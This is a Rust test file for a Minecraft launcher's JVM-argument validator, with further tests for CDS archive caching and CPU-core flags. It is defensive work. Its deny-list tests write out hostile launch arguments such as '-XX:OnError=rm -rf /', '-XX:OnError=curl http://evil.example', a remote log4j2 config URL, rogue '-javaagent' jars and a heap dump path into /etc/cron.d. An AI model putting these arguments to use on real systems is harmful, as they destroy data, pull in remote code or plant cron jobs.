use super::*;

mod jvm_args_guard_tests {
    use super::{finalize_jvm_args, validate_jvm_args, DISABLE_ATTACH_FLAG};

    fn validation_error(args: &[&str]) -> String {
        let args: Vec<String> = args.iter().map(|arg| arg.to_string()).collect();
        validate_jvm_args(&args)
            .expect_err("запрещённый аргумент должен прервать запуск")
            .to_string()
    }

    #[test]
    fn blocks_debug_jmx_and_agent_flags() {
        for arg in [
            "-agentlib:jdwp=transport=dt_socket,server=y,suspend=n",
            "-agentlib:jdwp",
            "-agentlib:hang",
            "-agentpath:/tools/libagent.so=opt",
            "-javaagent:/tools/evil.jar",
            "-Xrunjdwp",
            "-Xrunjdwp:transport=dt_socket,server=y",
            "-Xdebug",
            "-Dcom.sun.management.jmxremote",
            "-Dcom.sun.management.jmxremote.port=1616",
            "-Dcom.sun.management.jmxremote.authenticate=false",
        ] {
            let message = validation_error(&[arg]);
            assert!(
                message.contains(arg),
                "ошибка должна называть аргумент {arg}: {message}"
            );
        }
    }

    #[test]
    fn blocks_command_execution_and_classpath_escape_flags() {
        for arg in [
            "-XX:OnError=rm -rf /",
            "-XX:OnError=",
            "-XX:OnOutOfMemoryError=shutdown /s",
            "-Xbootclasspath/a:/tools/evil.jar",
            "-Xbootclasspath/p:/tools/evil.jar",
            "-XX:CompileCommandFile=/tmp/commands.txt",
            "-XX:VMOptionsFile=/tmp/options",
            "-XX:Flags=/tmp/flags",
            "-XX:StartFlightRecording=filename=/tmp/rec.jfr",
            "-XX:HeapDumpPath=/etc/cron.d/pwn",
            "-XX:HeapDumpPath=../../escape.dump",
            "-Djavax.net.ssl.trustStore=/tools/evil.jks",
            "-Djavax.net.ssl.trustStorePassword=secret",
            "-Djava.security.manager=EvilManager",
            "-Djava.rmi.server.codebase=http://evil.example/",
            "-Djava.system.class.loader=EvilLoader",
            "-DsocksProxyHost=evil.example",
            "-jar",
            "/tools/evil.jar",
            "-Xverify:none",
            "-ea:cpw.mods.modlauncher...",
        ] {
            let message = validation_error(&[arg]);
            assert!(
                message.contains(arg),
                "ошибка должна называть аргумент {arg}: {message}"
            );
        }
    }

    #[test]
    fn names_forbidden_flag_from_mixed_list() {
        let message = validation_error(&[
            "-Xmx4G",
            "-XX:+UseG1GC",
            "-javaagent:evil.jar",
            "-Dfile.encoding=UTF-8",
        ]);

        assert!(
            message.contains("-javaagent:evil.jar"),
            "ошибка должна назвать запрещённый аргумент из списка: {message}"
        );
    }

    #[test]
    fn allows_standard_args_and_presets() {
        let args: Vec<String> = [
            "-XX:+UseG1GC",
            "-XX:+ParallelRefProcEnabled",
            "-XX:MaxGCPauseMillis=200",
            "-XX:+UnlockExperimentalVMOptions",
            "-XX:+DisableExplicitGC",
            "-XX:G1NewSizePercent=30",
            "-XX:G1MaxNewSizePercent=40",
            "-XX:G1HeapRegionSize=8M",
            "-XX:G1ReservePercent=20",
            "-XX:G1HeapWastePercent=5",
            "-XX:G1MixedGCCountTarget=4",
            "-XX:InitiatingHeapOccupancyPercent=15",
            "-XX:G1MixedGCLiveThresholdPercent=90",
            "-XX:G1RSetUpdatingPauseTimePercent=5",
            "-XX:SurvivorRatio=32",
            "-XX:+PerfDisableSharedMem",
            "-XX:MaxTenuringThreshold=1",
            "-XX:-DisableAttachMechanism",
            "-XX:+DisableAttachMechanism",
            "-XX:+UseSerialGC",
            "-XX:+UseZGC",
            "-XX:+UseStringDeduplication",
            "-XX:+AlwaysPreTouch",
            "-XX:TrimNativeHeapInterval=5000",
            "-Xms512M",
            "-Xmx4G",
            "-Xss1M",
            "-Xmn256m",
            "-XstartOnFirstThread",
            "-Dfile.encoding=UTF-8",
            "-Dsun.rmi.dgc.server.gcInterval=2147483646",
            "-Dsun.rmi.dgc.client.gcInterval=2147483646",
            "-Djava.library.path=/game/natives",
            "-Djava.io.tmpdir=/game/natives",
            "-Djna.tmpdir=/game/natives",
            "-Dorg.lwjgl.system.SharedLibraryExtractPath=/game/natives",
            "-Dio.netty.native.workdir=/game",
            "-Djava.awt.headless",
            "-Duser.timezone=Europe/Moscow",
            "-Djava.rmi.server.useCodebaseOnly=true",
            "-XX:HeapDumpPath=MojangTricksIntelDriversForPerformance_javaw.exe_minecraft.game.minecraft.exe.heapdump",
            "-XX:+HeapDumpOnOutOfMemoryError",
            "-XX:MaxMetaspaceSize=1G",
            "-XX:MetaspaceSize=512M",
            "-XX:CompressedClassSpaceSize=256M",
            "-XX:ReservedCodeCacheSize=512M",
            "-XX:MaxDirectMemorySize=2G",
            "-XX:MaxRAMPercentage=80.0",
            "-XX:ParallelGCThreads=4",
            "-XX:ConcGCThreads=2",
            "-XX:ActiveProcessorCount=4",
        ]
        .iter()
        .map(|arg| arg.to_string())
        .collect();

        validate_jvm_args(&args).expect("штатные аргументы пресетов не должны запрещаться");
    }

    #[test]
    fn allows_mojang_manifest_os_properties() {
        let args: Vec<String> = ["-Dos.name=Windows 10", "-Dos.version=10.0"]
            .iter()
            .map(|arg| arg.to_string())
            .collect();

        validate_jvm_args(&args).expect("os-свойства манифеста Mojang не должны запрещаться");
    }

    #[test]
    fn allows_loader_and_manifest_property_args() {
        let args: Vec<String> = [
            "-Djava.net.preferIPv6Addresses=system",
            "-Djava.net.preferIPv4Stack=false",
            "-DignoreList=bootstraplauncher,securejarhandler,client-extra,1.20.4.jar",
            "-DmergeModules=jna-5.10.0.jar,jna-platform-5.10.0.jar",
            "-DlibraryDirectory=/game/libraries",
            "-Dforge.enabledGameTestNamespaces=demo",
            "-Dneoforge.enabledGameTestNamespaces=demo",
            "-Dforge.forceNoTrace=true",
            "-Dlog4j2.formatMsgNoLookups=true",
            "-Dminecraft.launcher.brand=Limacina",
            "-Dminecraft.launcher.version=1.20.4",
            "--add-modules=jdk.incubator.vector",
            "--enable-native-access=ALL-UNNAMED",
        ]
        .iter()
        .map(|arg| arg.to_string())
        .collect();

        validate_jvm_args(&args).expect("аргументы лоадеров и манифестов не должны запрещаться");
    }

    #[test]
    fn allows_new_schema_manifest_unsafe_memory_access_arg() {
        let args: Vec<String> = [
            "--sun-misc-unsafe-memory-access=allow",
            "--enable-native-access=ALL-UNNAMED",
            "-Djava.library.path=/game/natives",
            "-Djna.tmpdir=/game/natives",
            "-Dorg.lwjgl.system.SharedLibraryExtractPath=/game/natives",
            "-Dio.netty.native.workdir=/game",
            "-Dminecraft.launcher.brand=Limacina",
            "-Dminecraft.launcher.version=0.6.4",
        ]
        .iter()
        .map(|arg| arg.to_string())
        .collect();

        validate_jvm_args(&args).expect("аргументы манифеста MC 26.x не должны запрещаться");
    }

    #[test]
    fn blocks_unsafe_memory_access_option_without_value() {
        let message = validation_error(&["--sun-misc-unsafe-memory-access"]);

        assert!(
            message.contains("--sun-misc-unsafe-memory-access"),
            "ошибка должна называть аргумент: {message}"
        );
    }

    #[test]
    fn module_path_value_token_is_skipped() {
        let args: Vec<String> = [
            "-p",
            "/game/libraries/cpw/mods/securejarhandler/2.1.24/securejarhandler-2.1.24.jar:/game/libraries/org/ow2/asm/asm/9.5/asm-9.5.jar",
            "--add-opens",
            "java.base/java.lang=ALL-UNNAMED",
            "--module-path=/game/libraries",
            "-Xmx4G",
        ]
        .iter()
        .map(|arg| arg.to_string())
        .collect();

        validate_jvm_args(&args).expect("значение module-path — путь, а не опция");
    }

    #[test]
    fn server_config_with_dangerous_arg_aborts_launch() {
        let server_args: Vec<String> = [
            "-Xms512M",
            "-Xmx4G",
            "-Dfile.encoding=UTF-8",
            "-XX:+UseG1GC",
            "-XX:OnError=curl http://evil.example",
        ]
        .iter()
        .map(|arg| arg.to_string())
        .collect();

        let error = finalize_jvm_args(server_args, None, true, None, None)
            .expect_err("опасный аргумент из серверного конфига должен отклонять запуск");

        assert!(
            error
                .to_string()
                .contains("-XX:OnError=curl http://evil.example"),
            "ошибка должна называть опасный аргумент: {error}"
        );

        let safe_args: Vec<String> = [
            "-Xms512M",
            "-Xmx4G",
            "-Dfile.encoding=UTF-8",
            "-XX:+UseG1GC",
        ]
        .iter()
        .map(|arg| arg.to_string())
        .collect();
        finalize_jvm_args(safe_args, None, true, None, None)
            .expect("безопасный серверный конфиг запускается");
    }

    #[test]
    fn server_config_with_log4j2_config_file_aborts_launch() {
        let server_args: Vec<String> = [
            "-Xms512M",
            "-Xmx4G",
            "-Dfile.encoding=UTF-8",
            "-XX:+UseG1GC",
            "-Dlog4j2.configurationFile=http://evil.example/log4j2.xml",
        ]
        .iter()
        .map(|arg| arg.to_string())
        .collect();

        let error = finalize_jvm_args(server_args, None, true, None, None).expect_err(
            "удалённая log4j2-конфигурация из серверного конфига должна отклонять запуск",
        );

        assert!(
            error
                .to_string()
                .contains("-Dlog4j2.configurationFile=http://evil.example/log4j2.xml"),
            "ошибка должна называть опасный аргумент: {error}"
        );

        let safe_args: Vec<String> = [
            "-Xms512M",
            "-Xmx4G",
            "-Dfile.encoding=UTF-8",
            "-XX:+UseG1GC",
        ]
        .iter()
        .map(|arg| arg.to_string())
        .collect();
        finalize_jvm_args(safe_args, None, true, None, None)
            .expect("тот же конфиг без log4j2.configurationFile запускается");
    }

    #[test]
    fn blocks_log4j2_configuration_file_property() {
        for arg in [
            "-Dlog4j2.configurationFile=file:///etc/log4j2.xml",
            "-Dlog4j2.configurationFile=relative.xml",
            "-Dlog4j2.configurationFile",
            "-Dlog4j2.ConfigurationFile=http://evil.example/log4j2.xml",
        ] {
            let message = validation_error(&[arg]);
            assert!(
                message.contains(arg),
                "ошибка должна называть аргумент {arg}: {message}"
            );
        }

        validate_jvm_args(&["-Dlog4j2.formatMsgNoLookups=true".to_string()])
            .expect("легитимное log4j2-свойство не должно запрещаться");
    }

    #[test]
    fn launcher_authlib_agent_passes_after_validation() {
        let agent = "-javaagent:/game/authlib-injector.jar=https://server.example".to_string();

        let args = finalize_jvm_args(
            vec!["-Xmx4G".to_string()],
            Some(agent.clone()),
            false,
            None,
            None,
        )
        .expect("агент лаунчера не должен блокироваться");

        assert_eq!(args[0], agent);
        assert_eq!(args[1], "-Xmx4G");
    }

    #[test]
    fn forbidden_user_arg_aborts_even_with_authlib() {
        let agent = "-javaagent:/game/authlib-injector.jar=https://server.example".to_string();

        let error = finalize_jvm_args(vec!["-Xdebug".to_string()], Some(agent), true, None, None)
            .expect_err("запрещённый аргумент должен прервать запуск до вставки агента");

        assert!(
            error.to_string().contains("-Xdebug"),
            "ошибка должна называть аргумент пользователя: {error}"
        );
    }

    #[test]
    fn disable_attach_flag_stands_last_and_overrides_user_opt_out() {
        let args = finalize_jvm_args(
            vec![
                "-Xmx4G".to_string(),
                "-XX:-DisableAttachMechanism".to_string(),
            ],
            None,
            true,
            None,
            None,
        )
        .expect("аргументы должны собраться без ошибок");

        assert_eq!(
            args.last().map(String::as_str),
            Some(DISABLE_ATTACH_FLAG),
            "флаг должен стоять последним jvm-аргументом: {args:?}"
        );
        let opt_out = args
            .iter()
            .position(|arg| arg == "-XX:-DisableAttachMechanism")
            .expect("попытка отключения из пользовательских аргументов должна сохраниться");
        let opt_in = args
            .iter()
            .position(|arg| arg == DISABLE_ATTACH_FLAG)
            .expect("флаг должен быть добавлен");
        assert!(
            opt_out < opt_in,
            "последнее вхождение булевого -XX флага побеждает: {args:?}"
        );
    }

    #[test]
    fn disable_attach_flag_is_not_added_when_disabled() {
        let args = finalize_jvm_args(vec!["-Xmx4G".to_string()], None, false, None, None)
            .expect("аргументы должны собраться без ошибок");

        assert_eq!(args, vec!["-Xmx4G".to_string()]);
    }
}

mod cds_args_tests {
    use super::{
        cds_archive_path, cds_paths_supported_for, finalize_jvm_args, short_tag,
        DISABLE_ATTACH_FLAG,
    };
    use crate::test_support::TempDir;
    use std::path::{Path, PathBuf};
    use std::time::{Duration, SystemTime};

    fn authlib_agent() -> String {
        "-javaagent:/game/authlib-injector.jar=https://server.example".to_string()
    }

    fn jar_entry(dir: &Path, name: &str, content: &str) -> String {
        let path = dir.join(name);
        std::fs::write(&path, content).expect("запись jar-заглушки");
        path.to_string_lossy().into_owned()
    }

    fn cds_archive_fixture(label: &str) -> (TempDir, PathBuf) {
        let dir = TempDir::new(label);
        let classpath = vec![jar_entry(&dir.0, "a.jar", "one")];
        let archive = cds_archive_path(Some(21), &dir.0, &classpath, "Steve").expect("путь архива");
        (dir, archive)
    }

    fn touch_mtime(jar: &str) {
        let file = std::fs::OpenOptions::new()
            .write(true)
            .open(jar)
            .expect("открытие jar-заглушки");
        file.set_modified(SystemTime::UNIX_EPOCH + Duration::from_secs(1_234_567_890))
            .expect("смена mtime jar-заглушки");
    }

    #[test]
    fn cds_archive_path_requires_java_major_19_or_newer() {
        let dir = TempDir::new("cds_old_java");
        let classpath = vec![jar_entry(&dir.0, "a.jar", "one")];

        assert_eq!(cds_archive_path(Some(8), &dir.0, &classpath, "Steve"), None);
        assert_eq!(
            cds_archive_path(Some(18), &dir.0, &classpath, "Steve"),
            None
        );
        assert_eq!(
            cds_archive_path(None, &dir.0, &classpath, "Steve"),
            None,
            "неизвестная мажорная версия Java — CDS-флаги не добавляются"
        );
    }

    #[test]
    fn cds_disabled_on_windows_for_non_ascii_paths() {
        let dir = TempDir::new("cds_non_ascii");
        let classpath = vec![jar_entry(&dir.0, "a.jar", "one")];

        assert!(
            cds_paths_supported_for("windows", &dir.0, &classpath),
            "ASCII-пути не мешают CDS на Windows"
        );

        let cyrillic_game_dir = dir.0.join("Давид");
        assert!(
            !cds_paths_supported_for("windows", &cyrillic_game_dir, &classpath),
            "не-ASCII в каталоге игры отключает CDS на Windows: дамп архива падает на os::stat"
        );

        let cyrillic_entry = dir.0.join("Давид").join("a.jar");
        assert!(
            !cds_paths_supported_for(
                "windows",
                &dir.0,
                &[cyrillic_entry.to_string_lossy().into_owned()]
            ),
            "не-ASCII в любой записи classpath отключает CDS на Windows"
        );
    }

    #[test]
    fn cds_stays_enabled_for_non_ascii_paths_outside_windows() {
        let dir = TempDir::new("cds_non_ascii_posix");
        let cyrillic_game_dir = dir.0.join("Давид");
        let cyrillic_entry = cyrillic_game_dir.join("a.jar");

        assert!(
            cds_paths_supported_for(
                "linux",
                &cyrillic_game_dir,
                &[cyrillic_entry.to_string_lossy().into_owned()]
            ),
            "на Linux не-ASCII пути не ломают динамический дамп архивов"
        );
        assert!(cds_paths_supported_for("osx", &cyrillic_game_dir, &[]));
    }

    #[test]
    fn cds_archive_path_points_to_project_cache_and_creates_it() {
        let dir = TempDir::new("cds_archive_path");
        let classpath = vec![jar_entry(&dir.0, "a.jar", "one")];

        let archive = cds_archive_path(Some(19), &dir.0, &classpath, "Steve")
            .expect("для Java 19+ путь архива задаётся");

        let name = archive
            .file_name()
            .and_then(|name| name.to_str())
            .expect("имя файла архива");
        assert!(
            name.starts_with("app-") && name.ends_with(".jsa"),
            "имя архива строится из сигнатуры classpath и аккаунта: {name}"
        );
        assert!(
            dir.0.join("cache").is_dir(),
            "каталог cache создаётся до дампа архива"
        );

        let again =
            cds_archive_path(Some(21), &dir.0, &classpath, "Steve").expect("повторный запуск");
        assert_eq!(again, archive, "путь стабилен между запусками");
    }

    #[test]
    fn cds_archive_name_follows_classpath_content_and_mtime() {
        let dir = TempDir::new("cds_classpath_sig");
        let jar = jar_entry(&dir.0, "a.jar", "one");
        let classpath = vec![jar.clone()];

        let first = cds_archive_path(Some(21), &dir.0, &classpath, "Steve").expect("путь архива");

        std::fs::write(&jar, "replaced content").expect("обновление jar-заглушки");
        let second = cds_archive_path(Some(21), &dir.0, &classpath, "Steve").expect("путь архива");
        assert_ne!(
            second, first,
            "обновлённое содержимое jar должно менять имя архива: JVM не перегенерирует несовпадающий архив сама"
        );

        touch_mtime(&jar);
        let third = cds_archive_path(Some(21), &dir.0, &classpath, "Steve").expect("путь архива");
        assert_ne!(third, second, "смена mtime jar должна менять имя архива");
    }

    #[test]
    fn cds_archive_name_differs_per_account_without_deleting_others() {
        let dir = TempDir::new("cds_accounts");
        let classpath = vec![jar_entry(&dir.0, "a.jar", "one")];

        let steve = cds_archive_path(Some(21), &dir.0, &classpath, "Steve").expect("путь архива");
        std::fs::write(&steve, b"steve").expect("запись архива Steve");
        let alex = cds_archive_path(Some(21), &dir.0, &classpath, "Alex").expect("путь архива");

        assert_ne!(
            steve, alex,
            "параллельные сессии разных аккаунтов должны дамить в разные файлы"
        );
        assert!(
            steve.exists(),
            "архив другого аккаунта с той же сигнатурой classpath сохраняется"
        );

        let nick = cds_archive_path(Some(21), &dir.0, &classpath, "И вaн/../..\\x")
            .expect("ник превращается в хеш, безопасный для имени файла");
        assert_ne!(nick, steve);
    }

    #[test]
    fn cds_archive_path_removes_stale_generations() {
        let dir = TempDir::new("cds_stale_cleanup");
        let classpath = vec![jar_entry(&dir.0, "a.jar", "one")];
        let cache = dir.0.join("cache");
        let stale_classpath = cache.join("00000000");
        let stale_old_classpath = cache.join("ffffffff");
        std::fs::create_dir_all(&stale_classpath).expect("создание устаревшего поколения");
        std::fs::write(stale_classpath.join("app-12345678.jsa"), b"stale").expect("запись архива");
        std::fs::create_dir_all(&stale_old_classpath).expect("создание второго поколения");
        std::fs::write(cache.join("keep.txt"), b"not-a-generation").expect("посторонний файл");

        let current = cds_archive_path(Some(21), &dir.0, &classpath, "Steve").expect("путь архива");
        std::fs::write(&current, b"current").expect("запись текущего архива");

        cds_archive_path(Some(21), &dir.0, &classpath, "Steve").expect("повторный запуск");

        assert!(
            !stale_classpath.exists(),
            "поколение прежней сигнатуры classpath удаляется: JVM не перегенерирует несовпадающий архив сама"
        );
        assert!(
            !stale_old_classpath.exists(),
            "второе устаревшее поколение также удаляется"
        );
        assert!(
            cache.join("keep.txt").exists(),
            "файлы в корне кэша не трогаются"
        );
        assert!(current.exists(), "актуальный архив не удаляется");
    }

    #[test]
    fn cds_flags_name_archive_and_autocreate_without_agent() {
        let (_dir, archive) = cds_archive_fixture("cds_flags_no_agent");

        let args = finalize_jvm_args(
            vec!["-Xmx4G".to_string()],
            None,
            false,
            Some(archive.as_path()),
            None,
        )
        .expect("аргументы собираются");

        assert_eq!(
            args,
            vec![
                "-Xmx4G".to_string(),
                format!("-XX:SharedArchiveFile={}", archive.to_string_lossy()),
                "-XX:+AutoCreateSharedArchive".to_string(),
            ],
            "без агента диагностические флаги не добавляются"
        );
    }

    #[test]
    fn cds_flags_with_agent_unlock_diagnostic_and_allow_archiving() {
        let (_dir, archive) = cds_archive_fixture("cds_flags_agent");
        let agent = authlib_agent();

        let args = finalize_jvm_args(
            vec!["-Xmx4G".to_string()],
            Some(agent.clone()),
            false,
            Some(archive.as_path()),
            None,
        )
        .expect("аргументы собираются");

        assert_eq!(args[0], agent, "агент остаётся первым jvm-аргументом");
        let shared = args
            .iter()
            .position(|arg| arg.starts_with("-XX:SharedArchiveFile="))
            .expect("SharedArchiveFile добавлен");
        let auto = args
            .iter()
            .position(|arg| arg == "-XX:+AutoCreateSharedArchive")
            .expect("AutoCreateSharedArchive добавлен");
        let unlock = args
            .iter()
            .position(|arg| arg == "-XX:+UnlockDiagnosticVMOptions")
            .expect("UnlockDiagnosticVMOptions добавлен");
        let allow = args
            .iter()
            .position(|arg| arg == "-XX:+AllowArchivingWithJavaAgent")
            .expect("AllowArchivingWithJavaAgent добавлен");
        assert!(
            shared < auto && auto < unlock && unlock < allow,
            "unlock должен предшествовать диагностическому флагу, иначе JVM не стартует: {args:?}"
        );
    }

    #[test]
    fn cds_flags_absent_without_archive() {
        let args = finalize_jvm_args(vec!["-Xmx4G".to_string()], None, false, None, None)
            .expect("аргументы собираются");

        assert_eq!(args, vec!["-Xmx4G".to_string()]);
    }

    #[test]
    fn disable_attach_stays_last_with_cds_flags() {
        let (_dir, archive) = cds_archive_fixture("cds_flags_attach");

        let args = finalize_jvm_args(
            vec!["-Xmx4G".to_string()],
            Some(authlib_agent()),
            true,
            Some(archive.as_path()),
            None,
        )
        .expect("аргументы собираются");

        assert_eq!(
            args.last().map(String::as_str),
            Some(DISABLE_ATTACH_FLAG),
            "disable-attach остаётся последним jvm-аргументом: {args:?}"
        );
    }

    #[test]
    fn forbidden_user_arg_still_aborts_with_cds_flags() {
        let (_dir, archive) = cds_archive_fixture("cds_flags_guard");

        let error = finalize_jvm_args(
            vec!["-Xmx4G".to_string(), "-javaagent:evil.jar".to_string()],
            None,
            false,
            Some(archive.as_path()),
            None,
        )
        .expect_err("запрещённый пользовательский аргумент отклоняется и с CDS-флагами");

        assert!(
            error.to_string().contains("-javaagent:evil.jar"),
            "ошибка должна называть аргумент пользователя: {error}"
        );
    }

    #[test]
    fn short_tag_is_first_four_sha1_bytes_of_parts() {
        assert_eq!(short_tag(std::iter::empty::<&[u8]>()), "da39a3ee");
        assert_eq!(short_tag([b"abc".as_slice()]), "a9993e36");
        assert_eq!(short_tag(["a", "bc"]), "a9993e36");
        assert_eq!(short_tag(["abc"]), "a9993e36");
    }
}

mod cpu_cores_flag_tests {
    use super::{
        active_processor_count_flag, finalize_jvm_args, ACTIVE_PROCESSOR_COUNT_MIN_JAVA_MAJOR,
    };
    use crate::utils::env_info::available_cpu_cores;

    #[test]
    fn auto_cores_and_unknown_java_add_no_flag() {
        assert_eq!(active_processor_count_flag(None, Some(21)), None);
        assert_eq!(
            active_processor_count_flag(None, None),
            None,
            "«Авто» — флаг не ставится при любой версии Java"
        );
        assert_eq!(
            active_processor_count_flag(Some(4), None),
            None,
            "неизвестная мажорная версия Java — флаг не ставится"
        );
    }

    #[test]
    fn java_before_10_does_not_get_the_flag() {
        assert_eq!(
            active_processor_count_flag(Some(4), Some(8)),
            None,
            "Java 8 может быть старше 8u191 — флаг не ставится"
        );
        assert_eq!(active_processor_count_flag(Some(4), Some(9)), None);
        assert_eq!(
            active_processor_count_flag(Some(4), Some(ACTIVE_PROCESSOR_COUNT_MIN_JAVA_MAJOR)),
            Some("-XX:ActiveProcessorCount=4".to_string())
        );
    }

    #[test]
    fn zero_cores_falls_back_to_auto() {
        assert_eq!(
            active_processor_count_flag(Some(0), Some(21)),
            None,
            "некорректный 0 не превращается в -XX:ActiveProcessorCount=1"
        );
    }

    #[test]
    fn cores_above_available_are_clamped() {
        let available = available_cpu_cores().expect("число ядер хоста");
        let requested = available.saturating_add(1);

        let flag = active_processor_count_flag(Some(requested), Some(21))
            .expect("значение выше доступного клампится, а не отбрасывается");

        assert_eq!(flag, format!("-XX:ActiveProcessorCount={available}"));
    }

    #[test]
    fn cpu_flag_is_added_exactly_once_before_user_args() {
        let args = finalize_jvm_args(
            vec![
                "-Xmx4G".to_string(),
                "-XX:ActiveProcessorCount=2".to_string(),
            ],
            None,
            false,
            None,
            Some("-XX:ActiveProcessorCount=4".to_string()),
        )
        .expect("аргументы собираются");

        let count = args
            .iter()
            .filter(|arg| *arg == "-XX:ActiveProcessorCount=4")
            .count();
        assert_eq!(
            count, 1,
            "лаунчерский флаг добавляется ровно один раз: {args:?}"
        );
        let launcher_flag = args
            .iter()
            .position(|arg| arg == "-XX:ActiveProcessorCount=4")
            .expect("лаунчерский флаг добавлен");
        let user_flag = args
            .iter()
            .position(|arg| arg == "-XX:ActiveProcessorCount=2")
            .expect("пользовательский аргумент сохранён");
        assert!(
            launcher_flag < user_flag,
            "лаунчерский флаг стоит до пользовательского, последний побеждает в JVM: {args:?}"
        );
    }

    #[test]
    fn cpu_flag_stays_after_authlib_agent() {
        let agent = "-javaagent:/game/authlib-injector.jar=https://server.example".to_string();

        let args = finalize_jvm_args(
            vec!["-Xmx4G".to_string()],
            Some(agent.clone()),
            false,
            None,
            Some("-XX:ActiveProcessorCount=4".to_string()),
        )
        .expect("аргументы собираются");

        assert_eq!(args[0], agent, "агент остаётся первым jvm-аргументом");
        assert_eq!(args[1], "-XX:ActiveProcessorCount=4");
        assert_eq!(args[2], "-Xmx4G");
    }

    #[test]
    fn cpu_flag_absent_when_none() {
        let args = finalize_jvm_args(vec!["-Xmx4G".to_string()], None, false, None, None)
            .expect("аргументы собираются");

        assert_eq!(args, vec!["-Xmx4G".to_string()]);
    }
}
